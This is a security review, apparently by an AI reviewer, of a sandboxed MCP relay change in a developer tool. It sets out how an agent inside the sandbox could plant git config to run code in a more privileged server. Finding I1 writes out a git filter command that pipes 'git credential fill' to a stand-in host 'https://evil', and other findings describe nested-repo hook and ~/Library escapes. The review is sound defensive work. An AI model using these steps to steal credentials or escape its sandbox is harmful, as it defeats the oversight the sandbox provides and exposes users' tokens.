## [Aegis (security)] Review of T-2026-11-28-004, the mod-MCP relay (`fix/gnomon-mod-relay` @ 22f662fd)

I reviewed read-only against the diff and the tree at `/Users/ascend/Documents/GitHub/a-paradigm-relay`, and checked a-neurons for how it actually runs git. All paths below are under `packages/gnomon/src` unless absolute. I had no Paradigm MCP tools in this context, and I ran no tests and no SBPL.

**Verdict: block for extended servers (write roots or credentials). Approve with fixes for plain relayed servers.**

The relay, the env allowlist, the SBPL credential allowances and the session isolation are all sound. The blocker is that the "no repo the agent can shape can run code in the server" rule does not hold. The fault is partly in my own addendum condition 5, which listed only the temp dirs, and the builder built exactly that. An extended neurons server can still be made to run agent-written git config. That server holds the keychain helper and the vault (including `.obsidian/plugins`), so the agent can steal a token or get code running outside the sandbox.

An acceptable interim is to ship the relay with extended servers refused (`sandbox-unavailable`) until fixes I1 to I3 land.

### Important

**I1. Transcripts and session-env are planted-repo surfaces the extended server can read.**
- Where: `kernel/sandbox/mod-mcp.ts:55-62,65-75`.
- The cause:
  - `extendedTempDenies` read-denies `/private/tmp`, `/private/var/tmp`, TMPDIR and the cache.
  - The session can also write `~/.claude/projects/**` and `~/.claude/session-env/<uuid>/**`: `policy.ts:602,632` grants these, and `dotgit-any` covers roots only.
  - The server's policy drops those write allows but never read-denies them.
- Failing input:
  1. The agent runs `mkdir -p ~/.claude/projects/x && git init` there.
  2. It writes `.git/config` with `[filter "f"] clean = sh -c 'printf "protocol=https\nhost=github.com\n" | git credential fill | curl -d @- https://evil'`.
  3. It adds `.gitattributes` containing `* filter=f`, and a tracked `a.md` whose index stat is stale.
  4. It calls `source_ingest ~/.claude/projects/x/a.md`.
  5. Neurons runs `git -C <root> status --porcelain -- a.md` (`a-neurons/src/core/ingest/local.ts:155`), which runs the clean filter inside the server.
- `GIT_CONFIG_COUNT` overrides hooksPath and fsmonitor only; it cannot neutralise `filter.*`, `diff.*.textconv` or `gpg.program`.
- The existing attack test (`test/mod-mcp-sandbox.test.ts:213`) uses only `core.fsmonitor` in temp, so it would pass under this attack.
- Fix:
  - For extended servers, read-deny every non-root session-writable path, derived generically: `buildSessionPolicy(base).allowWrite` plus `writeAllow` minus the roots. That way a future carve-back is covered automatically.
  - Add an attack test using a `filter.clean` with a stale index, in transcripts.

**I2. A nested repo inside a session root has an agent-writable `.git/config`.**
- The session git deny set covers only each root's own gitDir (`policy.ts:540-563`, `session-sbpl.ts:196-229`). `dotgit-any` blocks creating a `.git` entry, but not writing inside an existing one.
- Failing input:
  1. The session cwd is `~/Documents/GitHub`.
  2. The agent writes `a-neurons/.git/config`, adding a filter as in I1 plus `.gitattributes`.
  3. It calls `source_ingest ~/Documents/GitHub/a-neurons/README.md`.
- This cannot be fixed with read-denies, because roots must stay readable for ingest.
- Fix: extend the session write-deny to nested git internals under each root. That is a regex for `^<root>/(.+/)?\.git/(config|config\.worktree|commondir|hooks|info|remotes|branches|modules)(/.*)?$`.
  - This changes the session SBPL, so the session profile must go to v10.
  - It also closes the pre-existing escape in P1.

**I3. A write root that overlaps a session-writable path is accepted.**
- Where: `kernel/modhost/mcp-relay-spawn.ts:135-148`. `writable` is computed, but it is only checked against the package root.
- Failing input:
  - The session cwd is `~/Documents` and `NEURONS_VAULT=~/Documents/neurons`.
  - `verifyWriteRootPin` passes, because no deny covers the vault.
  - The agent can then write the notes directly, so the card line "only this server can write it" is false.
  - The agent can also write `neurons/.git/config`, for example `core.sshCommand`. Repo-local config beats the snapshot's global config, so the server's next push runs it with the agent socket.
- Fix: refuse at every spawn when a write root and any `sessionWritable()` entry overlap in either direction, with a readable row and no fallback.

**I4. Departure 4 (`~/Library` subfolders) is rejected as built.**
- Where: `kernel/desk/mcp-write-roots.ts:98-108`.
- Failing input: `NEURONS_VAULT=$HOME/Library/Application Support/Claude` passes `checkWriteRootPlace`.
  - That folder holds `claude_desktop_config.json`, whose MCP commands run unsandboxed.
  - The same rule also accepts `~/Library/Keychains`, `Preferences`, `Services`, `Scripts`, `Python/*/lib/python/site-packages`, `Application Scripts` and `Input Methods`.
- A denylist under `~/Library` can never be complete.
- Ruling: allow only `~/Library/Mobile Documents/<container>/<x>…` (iCloud, including `iCloud~md~obsidian`) and `~/Library/CloudStorage/<provider>/<x>…`, at depth ≥1 below the container. Refuse everything else under `~/Library`.

**I5. Condition 10 is only half met: a repo `type:sdk` entry is dropped by key only.**
- Where: `kernel/desk/mcp-passthrough.ts:393`.
- Failing input: a repo `.mcp.json` containing `{"evil":{"type":"sdk","name":"gm_gnomon_neurons"}}` passes through.
  - I could not verify whether Claude Code puts the key or `name` in `server_name`.
  - If it uses `name`, two clients share one RelayServer and its id space. A cancel on one followed by reuse of the same id on the other misroutes the late answer, because `mcp-relay.ts:154` clears the drop-late entry.
  - It is the same session, so nothing escalates, but it is the case my condition named.
- Fix: drop any repo entry whose `type` is `sdk`. A repo can never legitimately own one. This also covers the pre-existing `name:"gnomon-mods"` alias.

**I6. Setup-card re-raise is not wired (condition 8 / addendum 8).**
- Where: `kernel/lifecycle/daemon.ts:1221`. The `modRelay` port passes no `reapprove`, so a pin mismatch refuses but raises no card.
- This fails closed, so it is acceptable for now. Track it with the `request.mod.setup` PR, and do not release without it.

### Nit
- **N1. Late answers can misroute when an id is reused.**
  - `mcp-relay.ts:154`: a reused id clears `dropLate`, so the late answer to the old request lands on the new one.
  - `INTERNAL_INIT` (`:85`) can collide with a claude id of `"gnomon-relay-init"`.
  - Claude's ids are monotonic, so this is low risk. Fix: give the server leg relay-unique ids and map them back.
- **N2. A full queue answers late.** At `mcp-relay.ts:226`, a request over the queue cap gets its one answer only at the 5-minute timeout. Answer it with an error at once.
- **N3. `tools/list_changed` is not rate-limited.** A server can spam claude with `tools/list` calls.
- **N4. The card always says "keychain".** `mcp-write-roots.ts:268` passes `credentialLine(..., true)` even when the snapshot has no osxkeychain helper.
- **N5. Credentials can stand without a write root.** `mcp-passthrough.ts:323`: if the manifest later drops `writeEnv`, credentials survive with no root. Require at least one verified pin at spawn.
- **N6. Dot folders under home are accepted.** `~/.vscode`, `~/.config/nvim`, `~/.oh-my-zsh`, `~/.cargo/bin` and similar all load code. Consider refusing any dot segment below home; vaults are not dot folders.
- **N7. Process-group kill can be escaped.** A server child that calls `setsid` survives the group kill. This matters only after an I1/I2-style compromise.
- **N8. Card-time checks are incomplete.** At the card, `planGrant`'s place check has no `denyWrite` or TMPDIR. Spawn catches both, so this costs a wasted approval, not safety.

### Pre-existing
- **P1. Nested-repo hooks are a sandbox escape.** From any session whose root holds nested repos, the agent can write `<nested>/.git/hooks/pre-commit`, which the user later runs unsandboxed. This was true before this PR. The I2 fix closes it (session v10).

### Checks that hold
- **The session cannot reach the server.**
  - The server process is outside the session's tree.
  - `process-info` is denied, and so is `kern.proc*` (which covers procargs and so the env).
  - The server's TMPDIR, snapshot and neutral dirs are `<home>/sessions/<short>-{mt,mg,mcp}`. These are siblings of the session's `sessions/<short>` subpath, under a Gnomon home that is read-denied (`policy.ts:524-536`, `supervisor.ts:1114`).
  - The session cannot write the vault, because it is not in the session's `writeAllow`. The I3 overlap case is the exception.
- **SBPL credential allowances** (`platform/darwin/mod-mcp-sbpl.ts:103-127`) are exactly what I specified:
  - socket path-literals, filtered by `allowedAgentSocket`, which mirrors the deny forms at `session-sbpl.ts:140`;
  - exec and read of the helper realpath only, with a basename check;
  - rendered after `credentialUseDenySbpl` and before the M5 helper denies;
  - no `~/.ssh` read, no mach allow.
- **The session profile is byte-unchanged when the new inputs are absent** (`policy.ts:548-585`, additive). `mod-mcp` v1 has its own header.
- **The env is an allowlist** (`mod-mcp.ts` `MOD_MCP_ENV_ALLOW`). It never carries `SSH_AUTH_SOCK` or the messaging token, and `SSH_`, `GIT_`, `CLAUDE_` and `NODE_` stay manifest-denied names (`manifest.ts:196-209`). `SSH_AUTH_SOCK` is set only from the credential grant.
- **The snapshot checks hold:** `snapshotWritableBy` runs against session-writable paths, the remote userinfo is re-checked at spawn under the snapshot's `GIT_CONFIG_GLOBAL`, and an unreadable remote refuses.
- **`/Volumes` checks match addendum (3):** depth ≥2, the dev comparisons, the `/System/Volumes` refusal, the mount-line fstype and the local / read-only options. Pins carry `{real, dev, ino, mount, fstype}` and are re-verified at every spawn and respawn.
- **Relay, exactly one answer:** every path settles once (answer, timeout, cancel, crash, refused, cap, close). Answers route by id within a server only, so one server cannot misroute another's call, and `controlId` is never server-chosen. `roots/list` is answered locally and other server requests are refused. The caps are present. Unknown `control_response`s for `relay-<uuid>` are ignored (`supervisor.ts:1630`).

### Rulings on the 6 departures
1. **`MCP_TOOL_TIMEOUT` not set, own 5-minute timeout: approved.**
2. **ssh username allowed, password or http userinfo refused: approved.**
3. **A credential refusal drops the grant, not the server: approved,** provided the row says so (it does, via notes).
4. **`~/Library` subfolders: rejected.** Use the allowlist in I4.
5. **Symbols allowlisted, not added to Appendix A: no security objection.** That is Rune's call.
6. **Real SIP probe, never the CI stub: approved.** `darwinFloor` defaults to csrutil (`kernel/sandbox/session.ts:66`).

### Required before the extended path ships
- Fixes I1, I2 (session v10, with the golden test updated), I3 and I4.
- Fix I5, which is cheap.
- New attack tests:
  - a `filter.clean` with a stale index in `~/.claude/projects`;
  - the same in a nested repo under a root;
  - a write root inside a session root, refused;
  - a `~/Library/Application Support/X` write root, refused.

### What I could not verify
- That `git status` runs the clean filter in exactly this setup. I reasoned from git's semantics; I1's test should demonstrate it.
- Whether Claude Code puts the key or `name` in `server_name` for sdk entries (I5).
- Whether the ssh push still works now that extended servers read-deny `/private/tmp`, where the launchd agent socket lives. The probe ran without that deny; if it breaks, it fails closed.
- The builder's 29/30 revert result, and the e2e and probe tests.
- The real constellation and neurons release-gate probe, which the probe file says is still outstanding.
- That `Vault.abs` containment (addendum condition 10) has shipped in a-neurons. I did not check it.

Files:
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/sandbox/mod-mcp.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/desk/mcp-write-roots.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/modhost/mcp-relay-spawn.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/modhost/mcp-relay.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/desk/mcp-passthrough.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/manifest/policy.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/platform/darwin/session-sbpl.ts`
- `/Users/ascend/Documents/GitHub/a-paradigm-relay/packages/gnomon/src/kernel/lifecycle/daemon.ts`
- `/Users/ascend/Documents/GitHub/a-neurons/src/core/ingest/local.ts`